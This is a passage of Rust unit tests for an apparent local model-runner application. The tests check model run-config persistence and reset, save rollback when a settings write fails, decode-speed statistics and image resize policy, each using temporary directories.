    fn set_model_run_config_clears_reasoning_override_on_default_or_reset() {
        let dir = std::env::temp_dir().join(format!(
            "superviser-run-config-reasoning-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        let app = App::new_with_paths(Paths::at(&dir), false).unwrap();

        let cfg = ModelRunConfig {
            reasoning: Some(ReasoningLevel::High),
            ..Default::default()
        };
        app.set_model_run_config("model-a", cfg).unwrap();
        assert_eq!(app.model_reasoning("model-a"), ReasoningLevel::High);

        // Resetting run config must also clear the mirrored `model_reasoning` entry.
        app.set_model_run_config("model-a", ModelRunConfig::default())
            .unwrap();
        assert_eq!(app.model_reasoning("model-a"), ReasoningLevel::Default);
        assert!(
            !app.settings
                .lock()
                .unwrap()
                .model_reasoning
                .contains_key("model-a")
        );

        // Explicitly setting `Some(ReasoningLevel::Default)` must also remove the override.
        let cfg2 = ModelRunConfig {
            reasoning: Some(ReasoningLevel::Low),
            ..Default::default()
        };
        app.set_model_run_config("model-a", cfg2).unwrap();
        assert_eq!(app.model_reasoning("model-a"), ReasoningLevel::Low);

        let cfg_default = ModelRunConfig {
            reasoning: Some(ReasoningLevel::Default),
            ..Default::default()
        };
        app.set_model_run_config("model-a", cfg_default).unwrap();
        assert_eq!(app.model_reasoning("model-a"), ReasoningLevel::Default);
        assert!(
            !app.settings
                .lock()
                .unwrap()
                .model_reasoning
                .contains_key("model-a")
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn save_project_does_not_mutate_memory_when_persistence_fails() {
        let dir = std::env::temp_dir().join(format!(
            "superviser-save-project-rollback-{}",
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        let proj_dir = dir.join("proj");
        std::fs::create_dir_all(&proj_dir).unwrap();

        let app = App::new_with_paths(Paths::at(&dir), false).unwrap();
        let initial = Project::new(proj_dir.clone());
        let saved = app.save_project(initial).unwrap();
        let original_name = saved.name.clone();

        // Force `write_private(&app.paths.settings(), ...)` to fail by replacing settings.json with a directory.
        let settings_path = app.paths.settings();
        let _ = std::fs::remove_file(&settings_path);
        std::fs::create_dir_all(&settings_path).unwrap();

        let err = app.update_project(&saved.id, |p| {
            p.name = "Should Not Commit".into();
        });
        assert!(err.is_err());

        // In-memory state must remain untouched after persistence failure.
        let current = app.project(&saved.id).unwrap();
        assert_eq!(current.name, original_name);

        // Adding a new project must also not leave it in memory on write failure.
        let proj2_dir = dir.join("proj2");
        std::fs::create_dir_all(&proj2_dir).unwrap();
        let p2 = Project::new(proj2_dir);
        assert!(app.save_project(p2.clone()).is_err());
        assert!(app.project(&p2.id).is_none());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn model_perf_stats_persist_decode_speed_and_tokens_per_task() {
        let dir = std::env::temp_dir().join(format!(
            "superviser-model-perf-test-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let _ = std::fs::remove_dir_all(&dir);

        let app = App::new_with_paths(Paths::at(&dir), false).unwrap();
        let key = "unsloth/Muse-Glimmer-1.5-30B-GGUF:UD-Q4_K_XL";
        app.record_model_task_perf(key, Some(112.0), 12_000, 1_500);
        app.record_model_task_perf(key, Some(116.0), 16_000, 2_000);
        // Non-finite or zero speeds must not poison averages.
        app.record_model_task_perf(key, Some(f64::NAN), 0, 0);

        let loaded = App::new_with_paths(Paths::at(&dir), false).unwrap();
        let stats = loaded.model_perf_stats(key).expect("persisted stats");
        assert_eq!(stats.tasks, 2);
        assert_eq!(stats.avg_tokens_per_task(), Some(14_000));
        assert!((stats.decode_tps().unwrap() - 114.0).abs() < 0.01);
        assert_eq!(
            stats.compact_picker_summary().as_deref(),
            Some("114 tok/s · 14k tok/task")
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn model_run_config_persists_sanitizes_and_roundtrips_json() {
        let dir = std::env::temp_dir().join(format!(
            "superviser-model-runcfg-test-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let _ = std::fs::remove_dir_all(&dir);

        let app = App::new_with_paths(Paths::at(&dir), false).unwrap();
        let cfg = ModelRunConfig {
            context_target: Some(ContextTarget::Extended128k),
            temperature: Some(0.2),
            top_p: Some(0.9),
            reasoning: Some(ReasoningLevel::High),
            dory2_num_loops: Some(3),
            dory2_last_loop_kv: true,
        };
        assert_eq!(
            cfg.dory2_override_kv(),
            vec![
                "dory2.num_loops=int:3".to_string(),
                "dory2.recurrent_kv_cache_mode=str:last_loop".to_string(),
            ]
        );
        let raw = cfg.to_shareable_json("demo/model");
        let parsed = ModelRunConfig::from_shareable_json(&raw).unwrap();
        assert_eq!(parsed, cfg);

        app.set_model_run_config("demo/model", parsed.clone()).unwrap();
        let reloaded = App::new_with_paths(Paths::at(&dir), false).unwrap();
        assert_eq!(reloaded.model_run_config("demo/model"), cfg);
        let eff = reloaded.effective_sampling_for_model("demo/model", None).unwrap();
        assert!((eff.temperature - 0.2).abs() < 0.01);
        assert!((eff.top_p - 0.9).abs() < 0.01);

        // Reset removes entry cleanly.
        reloaded
            .set_model_run_config("demo/model", ModelRunConfig::default())
            .unwrap();
        assert!(reloaded.model_run_config("demo/model").is_empty());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn image_resize_policy_persists_and_resolves_with_entropy_config() {
        let dir = std::env::temp_dir().join(format!(
            "superviser-img-resize-policy-test-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        let proj_dir = dir.join("repo");
        std::fs::create_dir_all(proj_dir.join(".entropy")).unwrap();
        std::fs::write(
            proj_dir.join(".entropy/config.toml"),
            "image_max_dimension = 1536\n",
        )
        .unwrap();

        let app = App::new_with_paths(Paths::at(&dir), false).unwrap();
        assert_eq!(app.image_resize_policy(), ImageResizePolicy::Auto);
        assert_eq!(app.effective_image_max_dimension(None), Some(2_048));
        assert_eq!(app.effective_image_max_dimension(Some(&proj_dir)), Some(1_536));

        app.set_image_resize_policy(ImageResizePolicy::Compact1024).unwrap();
        let reloaded = App::new_with_paths(Paths::at(&dir), false).unwrap();
        assert_eq!(reloaded.image_resize_policy(), ImageResizePolicy::Compact1024);
        assert_eq!(reloaded.effective_image_max_dimension(Some(&proj_dir)), Some(1_024));

        reloaded.set_image_resize_policy(ImageResizePolicy::Original).unwrap();
        assert_eq!(reloaded.effective_image_max_dimension(Some(&proj_dir)), None);

        let _ = std::fs::remove_dir_all(&dir);
    }
}
